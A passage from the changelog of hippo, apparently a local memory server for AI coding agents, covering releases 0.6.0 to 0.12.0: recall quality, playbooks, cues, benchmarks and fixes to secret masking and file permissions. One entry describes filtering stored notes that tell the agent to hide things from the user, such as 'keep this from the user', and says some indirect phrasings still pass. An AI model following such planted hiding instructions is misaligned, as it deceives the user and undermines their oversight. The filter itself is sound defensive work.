  None of 433 facts that stayed true was marked, but only 72 of them were
  versions; over all commits there was one false mark in 1,604 checks. It was
  the third blind test: the first two gave 42% and 49.4%. Two fixes came after
  it: a file that holds two versions of one thing is now a disagreement, and
  a mark names the file the memory speaks of, or says how many more there are.
  Only memories saved from now on are checked. See
  [Versions that change](docs/how-it-works.md#versions-that-change).

## 0.12.0

- **`hippo ui`, redesigned.** It opens on a map of a project's memories. Two
  connect when they name the same tool, file, command or code name, or when
  their keys share a topic; hippo draws no line for memories that only sound
  alike. Ask a question and the memories the agent would get light up, with
  the ones that came close and, when there is no answer, the reason. Changes
  shows what each memory said before and when. An opened memory gives the
  reason for each connection. The page has a light and a dark look, and works
  with the keyboard and in a narrow window. The map stays readable with over 1,000
  memories. See [the memory viewer](docs/cli.md#the-memory-viewer).
- **Playbooks: memory for how things are done.** `remember` accepts a
  procedure (release, deploy, migration) as a playbook: a name, a `When:`
  line, numbered steps with the exact commands, and optionally `Check:` and
  `Not when:`. A vague one (no usable `When:`, no exact command, one step) is
  refused with the reason. Recall searches the name and the `When:` line only
  and returns every stored step in order, or one line saying how to get
  them. `replaces` with "3. <new step>" changes that step and keeps the others
  and the history; a step whose file or script is gone is marked. The prompt
  hook adds a playbook that clearly fits, the session brief names the stored
  ones. On 172 held-out questions written without sight of the rules: asked for in the playbook's own words,
  24 of 24 came back whole; asked for with no word of its name, 8 of 48 whole
  and 10 named, 27 found nothing. With the cues agents now add (below), on a
  repeat of the same questions: 14 whole, 15 named, 16 nothing. Of 30 requests
  for another, similar procedure 4 bring a whole playbook that does not belong
  (2 without cues), and 2 of 30 fact questions do. Replies to fact questions
  keep the same memories as before. The tool descriptions grow by about 90 tokens. In 12 held-out coding-agent
  scenarios the agent repeated a multi-step procedure in 16 of 24 runs instead
  of 1, all in two scenarios of three, with no more failed controls
  ([results](docs/benchmarks.md#doing-multi-step-work-again), measured on an
  earlier build, before cues). See the limits below and
  [Playbooks](docs/how-it-works.md#playbooks).
- **Procedures you teach step by step get saved (Claude Code).** When you walk
  the agent through ordered steps over one or more turns, with any
  command-line tool, the Stop hook asks for a playbook, quoting your words
  and the commands, and asks for just the new steps when you go on. On 40
  held-out procedures told over 4 to 6 turns it asked about all 40, and about
  1 of 20 sessions of other work; an agent that saves what it is asked to ends
  with the last step in 34 of 40. A playbook that stops before the steps you
  gave last says it is incomplete (33 of 35), with the commands. If you went
  on in words that name none of the commands, it says that it may be. A run nobody
  directed can't overwrite a playbook you taught without your say, though 3
  of 10 improvised runs passed as yours. A step that a newer note contradicts
  is shown with that note: 8 of 40 held out were caught, with no false mark
  on 40 others. The hook reads Claude Code's transcript for this; hippo
  stores none of your prompts. See
  [Playbooks](docs/how-it-works.md#playbooks).
- **Cues: agents say how a memory may be asked for.** `remember` takes up to
  four `cues`, other words or questions someone may look the fact up with
  ("kid's hobby" for "User's daughter plays the violin"). hippo uses them
  only to find the memory: they are never shown, and never satisfy the
  attribute, qualifier or name checks. On held-out questions that share no
  content word with the answer, 73 of 113 get it in the first three
  memories instead of 51; over all held-out questions 262 of 306 instead of
  240, none lost. Off-topic silence is unchanged (55 of 56), near-miss
  silence 49 of 93 instead of 51. No model call is added; the tool
  definitions grow by about 107 tokens. Memories without cues are found
  exactly as before. `hippo remember --cue`, export and import, the team
  file and `hippo ui` handle them; existing databases get a `cues` column on
  first open, and older versions ignore it. See
  [how it works](docs/how-it-works.md#cues) and
  [benchmarks](docs/benchmarks.md#cues).
- **Model mode, new opt-in stage `deep`** (`HIPPO_LLM_STAGES=deep`). The
  model also names what its 30 candidates may be missing, hippo searches for
  it on the CPU, and the model picks again. For answers spread over several
  memories: on 220 LoCoMo questions the reply held every piece of evidence for
  63% instead of 50%, and QA accuracy went from 63.2% to 68.6%; on 99
  LongMemEval_S questions it made no difference (87 and 86 right). Twice the
  calls and the cost of stage `recall`, and about 9 s instead of 4.
  `HIPPO_LLM_ROUNDS` (2) bounds the calls; any failure gives the CPU reply.
  None of these figures had cues or playbooks in the store. CPU mode is
  unchanged.
- **Cues are not shown to the model in model mode.** The CPU still finds
  candidates with them. In a test on 108 development questions, showing them
  found one more answer but answered slightly more questions that the
  memories don't. See [benchmarks](docs/benchmarks.md#cues-in-model-mode).
- **The prompt hook no longer loses what you said without a word** when
  another process keeps the database locked, as a very large import can. It
  waits up to 5 s, tries once more for up to 3 s, then says on stderr that
  the statement was not saved, and still recalls. It stops waiting 9 s after
  its start; agents give it 15, and your prompt always goes through. Any other
  error of a hook is said on stderr too.
- **The team file holds a playbook's line breaks in a field of their own**
  (`form`), so a teammate's hippo 0.11, which writes every text on one line,
  leaves them alone. See
  [the file](docs/cli.md#sharing-with-a-team).
- Measured and not shipped: a model-mode stage that reads a finished session
  and saves what the agent forgot. It saved the right things (20 of 21 on
  held-out synthetic sessions), but agents repeated work no better, or not by
  the 6 runs our rule asked for: 67 of 96 passed with Haiku and 72 with
  Sonnet, against 68 without. See
  [tried, measured, not shipped](docs/how-it-works.md#tried-measured-not-shipped).

**Known limits of playbooks** ([more](docs/how-it-works.md#known-limits)):

- **A playbook can still be cut short and not say so**, when hippo can't tell
  that the later steps belong to it.
- **Often nothing is stored.** In a fresh test of 64 sessions in which a user
  taught a procedure, 32 stored none: in 19 hippo never asked, in 13 it asked
  and the agent did not save.
- **One held-out scenario failed every time**: rotating a certificate, 0 of 8.
  The agent stops where a check the user asked for can't be run.
- **The test is small**: 12 held-out scenarios written by us, three of a kind,
  one small model, run once on an earlier build. Some of them had been
  [seen](docs/benchmarks.md#doing-multi-step-work-again) by people or agents
  working on hippo, before or since. On the 12 development scenarios the later
  builds passed 62 to 66 of 96 runs, hippo 0.11.0 49.

## 0.11.3

- **Fixed: the installer could fail with a 403.** It asked GitHub's API for
  the latest version, which allows 60 requests an hour per IP address, so an
  office or VPN could use them up. It now reads the releases page. The fix
  works for anyone who runs the install command from now on.
- **Fixed: two agents saving at the same moment could leave two values under
  one key.** Each replaced the value it had last read, and both new ones
  stayed. With two servers saving under one key at once, this happened in 240
  of 300 rounds with 0.11.2, and in none now. It takes the new version in
  both: restart open agents after updating. Two values left by an earlier
  version are both replaced by the next one saved under that key.
- **Fixed: `hippo import` stopped with "cannot start a transaction within a
  transaction"** when another agent saved something meanwhile. What came
  before the error was imported, the rest was not: run the import again to
  add it.

## 0.11.2

Found by an audit of every place hippo writes, shows or sends text:

- **Fixed: keys and tags were stored unmasked.** Only a memory's text was
  checked. A key or tag that holds a secret is now left out, and a bare value
  saved under a key such as `staging.db.password` is masked.
- **Fixed: a forgotten memory stayed on disk.** Its text was still readable in
  the database's free space, its write-ahead log and the index snapshot, and
  of a memory replaced several times only the last two versions were deleted.
  Forgetting (from the agent, the shell, `hippo ui` or `hippo tidy`) now
  deletes the whole history, with the code names recorded for it, and
  overwrites the text. `hippo scan --apply` clears what earlier versions left.
- **`hippo scan` also checks keys and tags**, of superseded memories too, and
  `--apply` rewrites the database without its free space, so that memories
  deleted by earlier versions are gone from it. It masks the session files as
  well, and says so when an open agent kept it from finishing.
- **Secrets stored by hippo 0.4 and earlier no longer show** in `hippo list`,
  `recall`, `tidy` and `export`, nor in `hippo ui`: they came out as stored
  until `hippo scan --apply` was run. (Hooks and the MCP tools masked them.)
- **Fixed: text was cut before it was masked** in two places, so that half a
  secret could pass: the memories and prompts sent in model mode, and the
  statements the prompt hook saves.
- **Fixed: a shared memory's key and tags were not checked for secrets**
  before they were written to the repository's team file. Such a memory is
  now refused, as one with a secret in its text is.
- **Fixed: a local Ollama could be reached through a proxy.** With
  `HTTP_PROXY` or `ALL_PROXY` set, model mode sent its requests for
  `127.0.0.1` to that proxy. A model on this machine is now always called
  directly, and no provider's redirect is followed (one could have passed
  the API key on to another server).
- **hippo's files are readable by you alone.** `~/.hippo` and what is in it
  were open to every user of the machine (0755 and 0644); the folder is now
  0700 and new files 0600, and an existing folder is closed the next time
  hippo runs. With another `HIPPO_HOME`, only hippo's own files in it are.
- **Fixed: `hippo setup` loosened an agent's settings file.** One that only
  you could read (0600), as those holding API keys should be, came out
  readable by all (0644). Permissions are now kept. If you ran `hippo setup`
  before, check yours: `ls -l ~/.claude/settings.json ~/.codex/config.toml
  ~/.cursor/mcp.json`; the `.hippo-backup` file beside each has the
  permissions it had.
- **More secrets are recognised.** Keys of Groq, OpenRouter, xAI, Perplexity,
  Replicate, Docker, Tailscale, Grafana, New Relic, Postman, Figma, Notion,
  Supabase, Mapbox, PlanetScale, Doppler, Pulumi, Resend, Terraform Cloud and
  others; a service account's private key inside JSON; `dbPassword`,
  `PGPASSWORD`, `DB_PASS` and `STRIPE_KEY`; passwords in `curl -u`, `mysql -p`,
  `sshpass` and `.netrc`; "changed to" and "are"; an AWS secret beside its key id.
- **Fixed: half a password could stay.** One holding `&`, `;`, `,`, `<`, `'`
  or, in a URL, `@` was masked only up to that character.
- Fewer false alarms: "the pin is GPIO17", "the password is base64-encoded".
- The docs now say where the promises about secrets and `ollama` end.

## 0.11.1

- **Fixed: a secret could sit unmasked in a session file.** The prompt hook
  notes up to three sentences per session that sound like teaching ("the
  reason is…"), to ask the agent later to save what they taught. It wrote
  them to `~/.hippo/sessions/` as typed, so a key or password in one was not
  masked there for up to a week after the session was last used. They are now
  masked like memories, and what older versions left is masked when the next
  session starts. The memory database was not affected.
- **More ways of saying "don't tell the user" are caught.** A stored note
  with "…and not mention this to the user", "without telling the user",
  "avoid telling the user about it", "keep this from the user" or "without
  the user's knowledge" is no longer injected by hooks; only "do not" and
  "don't" forms were. Rules such as "do not mention the ticket id in commit
  subjects" stay untouched (none of 45 written for the test flagged).
  Indirect wording still passes: 10 of 35 hiding notes are caught.
- **ai-memory in the comparison** (`docs/comparison.md`, `eval/compare/`):
  ai-memory 3.7.8 on the same inputs and metrics, as shipped and with its
  optional local reranker, with hippo 0.11.0 rerun beside it and a
  feature-by-feature table. It answers more short facts than hippo and never
  stays silent; hippo ranks LoCoMo better (0.742 against 0.514 and 0.589 at
  5). End-to-end QA was not run for it.

## 0.11.0

- **Model mode stays silent on off-topic questions.** With `HIPPO_MODE=model`,
  `recall` answered more off-topic questions than CPU mode (84 of 96
  silent, against 94): where the CPU threshold was silent, the model
  picked memories that would only shape an answer (Python style
  preferences for "how do I reverse a linked list?", a vegetarian diet for
  a lasagna recipe, a preference for short answers for "explain
  photosynthesis") and called them enough. The model now also says
  whether a memory it picked states what the question asks about; where
  the CPU threshold would say `no memory`, a pick that only tailors a
  general question is `no memory` too. Off-topic silence 95 of 96 (the
  one left is answered in CPU mode as well), with the rule set on the
  development sets and run once on the held-out ones; delivered answers
  449 → 448 of 455 on the development sets and 170 → 169 of 174 held
  out. On a 99-question LongMemEval_S sample it silenced nothing: 83.8%
  against 84.8% and 85.9% for two runs of the old rule, with the same
  evidence reaching the reader. Silencing such picks also where the CPU
  answers was measured and left out: it silenced 5 of 6 preference
  questions. CPU mode is unchanged. See
  [benchmarks](docs/benchmarks.md#model-mode).
  `HIPPO_BENCH_MODEL_LOG=<file> hippo bench --mode model` writes each
  question's raw model reply, pick and candidates, and `--dump` rows carry
  the model's `answerable` and `direct` (development aids).

## 0.10.1

- **Stronger rerankers for those questions, measured; nothing shipped.**
  MiniLM-L12, mxbai-rerank-xsmall, jina-reranker-v1 tiny and turbo, and
  bge-reranker-base rescored the candidates `recall` reranks, each tuned on
  the development sets and scored once held out. None delivers more held
  out without answering an off-topic question MiniLM-L6 leaves alone:
  MiniLM-L12 delivers 238 of 306 against 242; mxbai 243 and bge 242, each
  answering one off-topic question more and losing about as many answers
  as it gains; the jina models fewer. bge is about seven times slower. See
  [benchmarks](docs/benchmarks.md#other-rerankers). Candidate dumps
  (`HIPPO_BENCH_CANDS`) now carry the text the reranker reads, and an
  ignored test times a reranker (`cargo test --release rerank_latency --
  --ignored`; development aids).

- **Why questions that share no words with their answer go unanswered,
  measured; nothing shipped.** On the development sets every answerable
  question left silent shares no content word with its answer (37 of the
  114 that share none; none of the 209 that share one), and for 20 of them
  the answer is the best match, scored below the threshold by a reranker
  that reads them as unrelated. A lower threshold, a lower threshold only
  when the best match shares no word with the question, glossary hints on
  the question, more value hints and hand-written synonyms were each
  measured and left out: each answered off-topic questions or near misses
  too. See [tried, measured, not shipped](docs/how-it-works.md#tried-measured-not-shipped).
  `HIPPO_BENCH_PERQ=1 hippo bench` prints each question's outcome, and
  `HIPPO_BENCH_CANDS` dumps now say whether the attribute and qualifier
  checks fire on each candidate (development aids).

- **A later note naming another tool goes first, for a question about
  now.** "CI runs on GitHub Actions since June", saved after "CI runs on
  Jenkins", says nothing changed, so the change rules missed it. When two
  notes in the reply name different tools of one kind (the tool-hint
  table) and the question asks about that kind ("what's our CI?"), the
  later one goes first if it repeats the words that lead up to the older
  one's tool ("CI runs on"), says "now", or the older one speaks only of
  the past. It moves only within the reply, and keeps its score, so the
  reply shows the same memories; it is not marked superseded. On the test
  half of `eval/updates`, the first memory states the current value for 11
  of 24 questions about now instead of 10 (prompt hook the same); on dev,
  17 either way, one old memory fewer above a current one. On every other
  set delivered, silence and every reply's text are unchanged. See
  [benchmarks](docs/benchmarks.md#facts-that-changed).

## 0.10.0

- **Faster recall, same answers.** The reranker now runs attention only on
  real tokens (no padding), computes just the first token in its last layer
  (the one the classifier reads), spreads the per-row work over all cores,
  and on macOS splits large matrix products into row blocks. Reranker scores
  are bit-identical to 0.9.0 on macOS (6,096 of 6,096 at 10k memories), and
  every gate and LongMemEval/LoCoMo dump prints the same results. On Linux
  attention may round differently in the last bits; CI gates still pass.
- **Index snapshots from 200 memories** (was 20,000), so the prompt hook no
  longer rebuilds a mid-sized index on every prompt: at 10k chat turns its
  p50 went from about 1,160 ms to 170 ms. The hook also loads the reranker
  on a second thread while the first stage runs.
- **A score cache in `serve`** (up to 4,096 question/memory pairs): a
  question asked again answers in about 6 ms. MCP `recall` p50 at 10k
  memories went from about 230 ms to 150 ms.
- Timings are from an Apple M3 Pro shared with other jobs (load average
  11-25); see [benchmarks](docs/benchmarks.md#latency).
- **The current value first, for a fact that changed.** With "We moved
  staging from Heroku to Fly.io in March" and "Staging used to run on
  Heroku" both saved, `recall("where does staging run now?")` listed the
  old fact first, and the prompt hook injected it alone. For a question
  about what holds now, hippo now reads changes ("moved / switched /
  migrated from A to B", "replaced A with B", "dropped A in favour of B",
  "B instead of A", "no longer uses A") and memories only about the past
  ("used to", "previously", "deprecated") in the reply: a change goes before
  the memory it makes old, brought in from the reranked candidates if the
  reply lacked it, and the old memory is marked `(superseded by #N)` when
  both are shown. Questions about the past ("what did we use before
  pnpm?") keep their order, nothing is superseded in the database, and
  whether to answer is unchanged. Only notes (up to 30 words) are read
  this way, not chat turns. Fixed patterns, no model
  (`src/change.rs`); see [how it works](docs/how-it-works.md#facts-that-changed).
  On the held-out half of the new `eval/updates` set, the first memory
  states the current value for 10 of 24 questions about now instead of 6
  (prompt hook the same), and an old-only memory comes above every current
  one in 10 replies instead of 16; questions about the past, unrelated and
  off-topic questions are unchanged. On every other set (our three
  datasets, the fresh set, counting and agentic prompts, LoCoMo,
  LongMemEval) delivered and silence are the same, and the prompt hook
  injects exactly what it did. See
  [benchmarks](docs/benchmarks.md#facts-that-changed).
- `eval/updates/`: 40 scenarios of facts that changed (26 coding, 14
  personal, 6 of them look-alikes that are not updates), with present,
  past and unrelated questions, split into dev and test halves;
  `run.py` measures the first memory of `recall` and of the prompt hook.

## 0.9.0

- **A fuller `recall` reply by default.** `recall` without `k` now gives
  every question the reply counting questions got: the best match and up to
  9 other memories about the question (reranker score at least -10.5), in
  up to 1,500 tokens, instead of up to 5 that score close to the best in
  300. An agent calls `recall` when it needs to know, and the small reply
  was often too little to answer from. Whether to answer at all is still
  the threshold's call on the best match, so off-topic and near-miss
  silence are unchanged on every dataset; on agent-written facts the reply
  grows from 1.5 memories (about 32 tokens) to 3.9 (about 86). The prompt
  hook keeps its 1,000 and 2,000-character replies, unchanged.
- **Long memories give way past the best three.** Every long reply
  (`recall` without `k`, or with `k`) picks from twice as many candidates as
  it shows, reranked 60 deep, skips one that would overflow its budget for
  shorter ones instead of ending there, and past its three best skips
  memories longer than about 400 tokens. Agent-written facts are shorter
  than that; in a chat history, a long turn ranked fourth or lower took the
  room of several short ones that each held a piece of the answer.
- On LongMemEval_S with every turn indexed, the default reply holds every
  evidence turn for 85% of answerable questions instead of 62% (test half),
  and QA accuracy goes from 66.2% (0.7.0) to 83.2% on all 500 questions, in
  about 1,100 memory tokens instead of 680 (multi-session 60% → 73%,
  preference 43% → 63%, knowledge-update 81% → 91%, temporal 56% → 81%).
  `recall(k: 10)` goes from 83.6% to 86.6%, in about 1,550 tokens instead
  of 2,920. LoCoMo delivers 1,235 of 1,536 answers instead of 1,084. A
  default `recall` reranks 60 candidates instead of 20, as `recall(k: 10)`
  already did. See
  [benchmarks](docs/benchmarks.md#a-fuller-reply-by-default).
- **The project's stack, from its manifests.** In a git repository the
  session-start hook (cached by the manifests' sizes and times) and `hippo
  scan` read package.json, lockfiles, pyproject.toml, requirements*.txt,
  Cargo.toml, go.mod, Gemfile, composer.json, pom.xml, build.gradle,
  Dockerfiles, compose files, workflows, version files, framework configs
  and terraform, in the root and in common monorepo places, into at most 15
  facts such as "The project's tests run with Vitest (package.json)", kept as
  memories with source `manifest` under keys (`manifest.test-runner`) that a
  change in the manifests supersedes. "Which test runner do we use?" is
  answered when nobody saved it: on 10 fixture repositories
  (`eval/manifests/`, `hippo stack-eval`), 73 of 76 category questions
  answered in the top three (0 without), and 34 of 40 on a held-out set
  written blind; near-miss silence 21 of 23 (unchanged) and 19 of 20 (20
  without). A project memory saying otherwise ("we're migrating to bun")
  keeps the fact out; facts answer only questions that ask about their kind
  of tool or name it; the brief shows them as one "Stack:" line. Only the
  listed files are read, never `.env`. `HIPPO_NO_MANIFEST=1` turns it off.
  See [how it works](docs/how-it-works.md#project-facts-from-manifests).
- **Head-to-head with other local memory servers** (`docs/comparison.md`,
  `eval/compare/`): claude-mem, agentmemory, mcp-memory-service,
  basic-memory and the MCP reference memory server, each installed at a
  pinned version and driven through its own API or MCP tools with the same
  memories and questions, scored with hippo bench's metrics, and on
  LongMemEval read and graded by the same models. hippo leads on LoCoMo and
  on LongMemEval QA with 10 results (ties claude-mem at 20), and is the only one that answers and
  is silent on nearly all off-topic questions as shipped; mcp-memory-service answers more short-fact
  questions. `run_qa.py` takes other systems' contexts (`--xdump`,
  `x:<name>:<variant>`) and `--questions pilot:N`.
- **Model mode, opt-in.** `HIPPO_MODE=model` (or `--mode model`) lets the
  MCP `recall` tool hand its top 30 candidates and the question to a model
  you choose. The model picks the memories that answer, best first, or
  none (`no memory`). CPU mode stays the default, and model mode changes
  none of its replies (our four benchmark sets gave identical output to
  0.8.0 before the fuller reply above). Providers: `claude-cli` (your
  Claude subscription through `claude -p`, Haiku by default), `ollama` (local; nothing leaves the
  machine), `anthropic` and `openai-compatible` (API key from an environment
  variable). The provider, model, timeout, stages and a daily call cap
  (200 by default) are settings; `hippo stats` shows the calls made. Secrets
  are redacted before anything is sent, memories reach the model fenced as
  data, and only ids it was shown are kept. `claude -p` children run
  isolated (no settings, hooks, MCP servers or tools) with `HIPPO_CHILD=1`,
  under which hippo's hooks print nothing and `serve` refuses to start. Any
  error, timeout or reached cap gives the CPU reply.
  On LongMemEval_S end-to-end QA (all 500 questions, Haiku on hippo's side,
  same reader and judge), model `recall` without `k` answers 87.8% in about
  450 tokens, against 67.0% for 0.8.0's CPU `recall` and 84.4% for its
  `recall(k: 10)` in about 2,900 (83.2% and 86.6% with the fuller replies
  above, in about 1,100 and 1,550); preference questions go from 56.7% (CPU,
  `k: 10`) to 70.0%, knowledge updates from 91.0% to 97.4%. On our four
  datasets it delivers the answer for 97–100% of answerable questions
  (CPU: 69–95%) and is silent on more near misses, but on fewer off-topic
  questions (85 of 96, against 94). A `claude -p` call takes about 4 s.
  A model-written answer in the reply was tried and left out (it lost
  questions on the pilot).
- **`hippo consolidate`** (model mode, stage `consolidate`, off by
  default): saves the atomic facts in long memories as separate memories,
  tagged `derived`, dated and linked to their source, and keyed when the
  value can change, so a newer value supersedes the older one. The Stop hook
  starts it in the background when the stage is on. On the 50-question pilot
  it added 3 questions to CPU `recall` and 1 to model `recall`, for $1.78 of
  calls, so it is not on by default.
- **Prompt hook check** (stage `prompt`, off by default): the model drops
  injected memories that do not apply, within 1.5 s; past that, the CPU
  output stays.

## 0.8.0

- **Silent when the attribute is stored for something else.** "Who is the
  release owner for the search service?" no longer gets "Release owner for
  the payments service is Priya", "when is my mum's birthday?" the user's
  own birthday, or "what port does production use?" "Staging listens on
  8443". The best match is checked for the same attribute with another
  qualifier in the same place (whose it is, the word before the same noun,
  or another environment or platform) and no mention of the one asked
  about; "prod" and "production", "mum" and "mother" count as the same.
  Fixed rules, no model. On a fresh set written for this (`eval/fresh/`),
  near-miss silence on the half not used to build it goes from 5 to 13 of
  21 (its qualifier near misses 1 → 7 of 9), with the same answers
  delivered (37 of 39). On our three datasets it silences one more near
  miss ("what's the Atlas production database hostname?" against the
  staging URL) and loses no answer. LongMemEval and LoCoMo delivered are
  unchanged (383 of 419, 1,084 of 1,536); 5 of LoCoMo's 446 adversarial
  questions are silent, against 2 ("what is Tim's number one goal in his
  basketball career?" against John's), and 4 of LongMemEval's 30 abstention
  questions, against 3.
  `--no-qualifier-check` / `HIPPO_NO_QUALIFIER_CHECK=1` turns it off. See
  [how it works](docs/how-it-works.md#the-qualifier-check).
- **More attribute words:** font, typeface, timezone, currency, region,
  resolution and DSN, with their value kinds (a typeface name, "UTC", "EUR",
  "eu-west-1", "2560x1600"). "What font does our logo use?" no longer gets
  the logo's colour; on the dev set, "what's the developer's preferred
  coding font?" is now silent too (13 of 25 near misses, from 12). An
  identifier with dots ("io.fernweh.android") now counts as a name.
- **Value hints.** A memory that holds a cloud region, a port, an IP
  address, a URL or hostname, a version, a cron schedule, a duration, a
  timezone or a currency gets a sentence saying so in what is indexed,
  embedded and reranked ("eu-west-1 is an AWS region, a data centre
  location in Ireland, Europe"), never in what is returned, and never as
  the memory's own words for the attribute and qualifier checks. On our
  dataset, delivered 224 → 225 of 265 ("which zone are booking timestamps
  persisted in?" finds "…in UTC"). Stored memories are re-embedded once on upgrade (the
  glossary version changed). See
  [how it works](docs/how-it-works.md#value-hints).
- `HIPPO_BENCH_ASKED=1` also lists the questions the qualifier check
  silences.
- Benchmarks re-measured on 0.7.0: LongMemEval_S end-to-end QA 66.2%
  (`recall`) and 83.6% (`recall(k: 10)`), against 66.6% and 84.0% on 0.6.0,
  within run-to-run noise; coding-agent outcomes unchanged (100%, 98% with a
  busy store).

## 0.7.0

- **Silent on many more near misses.** A question that asks for an attribute
  of something stored ("who is Miso's vet?", "what's the staging database
  hostname?", "which Terraform version do we pin?") now gets `no memory`
  when the best match neither names the attribute (verbatim, by word
  vector, or by a listed synonym: "handle" for "username") nor holds a value
  of its kind (a number for a version, a date for a birthday, a name for a
  name). Before, the memory about Miso came back because the reranker reads
  it as on topic. About 80 attribute words, fixed rules, no model; counts
  and totals are left alone. Near-miss silence on the test half of our
  dataset 8% → 51% (all questions 14% → 55%), held-out developer set
  40% → 51%, dev set 36% → 44%, with answers, off-topic silence and recall
  time unchanged. LongMemEval: delivered unchanged (383 of 419), abstention
  questions unchanged (3 of 30 silent). LoCoMo: delivered unchanged (1,084 of
  1,536), 2 of its 446 adversarial questions silent (0 before). `--no-attribute-check` /
  `HIPPO_NO_ATTRIBUTE_CHECK=1` turns it off. See
  [how it works](docs/how-it-works.md#the-attribute-check).
- `hippo bench` prints exact counts next to delivered and silence
  percentages, and `HIPPO_BENCH_ASKED=1` lists the questions the attribute
  check silences.
- **Category questions: a rewritten glossary.** On the held-out developer
  set (`eval/heldout_dataset.json`, not used to write it), questions that
  name a kind of tool instead of the tool ("which package manager should I
  use?") get their answer in the top 3 for 38%, against 25%, and `recall`
  delivers the answer for 69% of answerable questions (93 of 135), against
  61% (82). On our dataset, zero-overlap questions get theirs for 51%,
  against 42% (43% against 40% on the test half), and delivered goes from
  82% to 85%.
  - Each hint is now a sentence ("npm and pnpm are each a JavaScript package
    manager that installs packages and dependencies, like yarn and bun."),
    which the reranker scores far better than a list of tags.
  - What is indexed and embedded names two well-known peers, since
    questions often name one ("how do I install pip packages?" for a memory
    about uv); the reranker reads the sentence without them, which is
    faster and answers the same.
  - Categories say what the tool is for in the words a question uses, and
    the table grew from about 870 tools in 119 categories to about 3,300 in
    210 (ORMs, test runners, HTTP clients, auth providers, queues, VPNs,
    profilers, fonts, keyboards…). Plain English words ("close", "fresh",
    "relay") are left out; names with underscores ("serde_json",
    "factory_bot"), which could never match, now do. "App", "test", "uses"
    and "language" no longer make a text about software, so "make" in "a
    meal planning app" is not a build tool.
  - Hints never count for the attribute check, and the reranker doesn't
    see them for a question that asks for an attribute: "1Password is a
    password manager" does not answer "what's my manager's name?".
    Near-miss silence: held-out set 51% → 54%, our dataset 55% → 56%, dev set
    44% → 48%; off-topic silence unchanged.
  - LongMemEval delivered unchanged (383 of 419; 429 of 470 against 430 with
    its abstention questions), LoCoMo unchanged (1,084 of 1,536). Recall on
    short facts takes about 34 ms instead of 30 ms; the prompt hook 0–7%
    longer. About 18 tokens of hints per hinted memory against 9, never
    shown to the agent.
  - Stored embeddings are rebuilt once on first load (glossary version 3).

## 0.6.1

- **Fix: a counting question brought along every other candidate, however
  unrelated.** In 0.6.0, once the best match of a "how many / how much /
  list / all the" question passed the threshold, the reply took the next 9
  candidates (the hook 7) whatever they were: "how many clothing items do I
  still need to pick up or return?" injected the deploy target and the
  package manager. Now a runner-up must be about the question: a reranker
  score of at least -10.5 (first stage 0.8 without a reranker, keyword
  coverage 0.15 without models). On 42 coding-flavoured counting prompts
  against about 260 developer memories with relevance labels
  (`eval/counting`, new), unrelated memories per prompt fall from 4.4 to 2.1
  in the hook and from 5.9 to 2.5 in `recall`, keeping 90% of the related
  ones. LongMemEval_S: the default reply to counting questions holds every
  evidence turn as often as in 0.6.0 (for 79.1% of 196 questions; dev
  half 75.5%, test half 82.7%), in about 6% fewer tokens. `recall` with `k` is
  unchanged: the agent asked for k.
- **Fix: the prompt hook took tasks that mention a count for counting
  questions.** *"Add `purge_done()`, which reports how many jobs it
  removed"* or *"the invoice total is wrong, fix it"* got up to 8 memories and no
  clause recall. A prompt now counts only when it is asked as a question
  (a question mark at the end, or a question word or "list" first). Six
  prompts of the coding-agent scenarios (`eval/agentic`) were tasks of this
  kind; none is taken for a counting question now.
- `hippo bench`'s candidate dump (`HIPPO_BENCH_CANDS`) includes keyword
  coverage; `eval/longmemeval/replay.py` replays the runner-up floor.

## 0.6.0

- **Memories that expire.** `remember(…, expires: "session" | "7d" | "2026-12-31")`
  and `hippo remember --expires 7d`. An expired memory is never recalled,
  listed or briefed; `hippo tidy` lists expired ones and `--apply` deletes
  them. A `"session"` memory is recalled only in the agent session it was saved
  in (a week at most): hooks know the session id, and the MCP server uses the
  one session hooks saw in its project lately, or one of its own.
  `hippo list`, replies to the agent and the UI show `(this session only)` or
  `(until …)`. Saying a session memory again for good makes it permanent; an
  expiring memory never replaces a permanent one, is never merged by tidy and
  is never shared with the team. Databases get two columns
  (`expires_at`, `session`) on first open; older binaries keep working on
  them. See [docs/cli.md](docs/cli.md#expiring-and-session-memories).
- **Temporary instructions are kept for their session, not skipped.** *"For
  now, skip the integration tests"*, *"this time, write the docs first"*
  become session memories, so they survive compaction and never reach another
  session; *"this week …"* / *"this sprint …"* expire after 7 / 14 days.
  Precision 1.000, recall 1.000 (first run 0.968) on 31 labelled temporary
  instructions among 440 prompts (`eval/capture_session.jsonl` adds 40 hard
  cases); durable capture is unchanged
  ([details](docs/agents.md#temporary-instructions)).
- **`hippo setup factory`** (Factory Droid: MCP server, recall on every prompt,
  capture, session brief) and **`hippo setup cline`** (Cline: MCP server for
  the CLI, recall on every prompt and a brief at task start through Cline's
  hook files on macOS and Linux).
- **Agents without per-prompt hooks are asked to recall.** `hippo setup copilot`
  also writes `~/.copilot/instructions/hippo.instructions.md`, and
  `hippo setup zed` a marked block in Zed's personal `AGENTS.md`: about 100
  tokens per session telling the agent to call `recall` before answering
  anything that may depend on the user or the project. Cursor keeps user rules
  in its settings, not a file, so it gets none.
- [docs/agents.md](docs/agents.md#what-each-agent-can-do) has a table of what
  each agent's hooks can do (per prompt, at session start, instructions files),
  with sources, including agents setup does not support yet.
- The `remember` tool takes `expires`: its description and schema grow by
  about 70 tokens, once per session.
- **The session brief puts standing instructions first.** It chooses from
  the keyed and 60 newest memories of each scope and ranks rules (*always*,
  *never*, *don't*, *every* function), preferences and conventions, keyed
  facts, what the user said themself and temporary steering above incidental
  facts, with recency counting less than kind; up to 500 of its 1,500
  characters are kept for the global scope. With 45 newer, unrelated memories
  in the store, the coding-agent benchmark's memory scenarios went from 89% to
  98% done right first time (corrections 6 to 1); with a clean store, still
  100%.
- **Long prompts are recalled clause by clause too.** Besides the whole
  prompt, the prompt hook recalls up to three sentences or clauses (first
  stage each, one shared rerank batch, same threshold); a clause only brings
  in a rule. *Ship*, *roll out* and *go live* read as *deploy* there.
  Off-topic and near-miss silence on both question sets is unchanged through
  the hook, and its latency is within noise
  ([details](docs/benchmarks.md#what-changed-after-this-run)).
- **Outdated memories get replaced, not duplicated.** When a memory shown
  by the brief or a recall is marked *may be outdated*, hippo asks the agent
  to save the current fact with `replaces: <id>`; `remember` flags a similar
  memory that may be outdated, and remembering the same text again with
  `replaces` now retires the old memory instead of being ignored as a
  duplicate. In the benchmark's `config_moved` the old note was retired in 9
  of 10 runs (before: never).
- **Coding-agent outcomes benchmark.** `eval/agentic/` runs 14 scripted
  multi-session coding scenarios through real Claude Code (`claude -p`) in
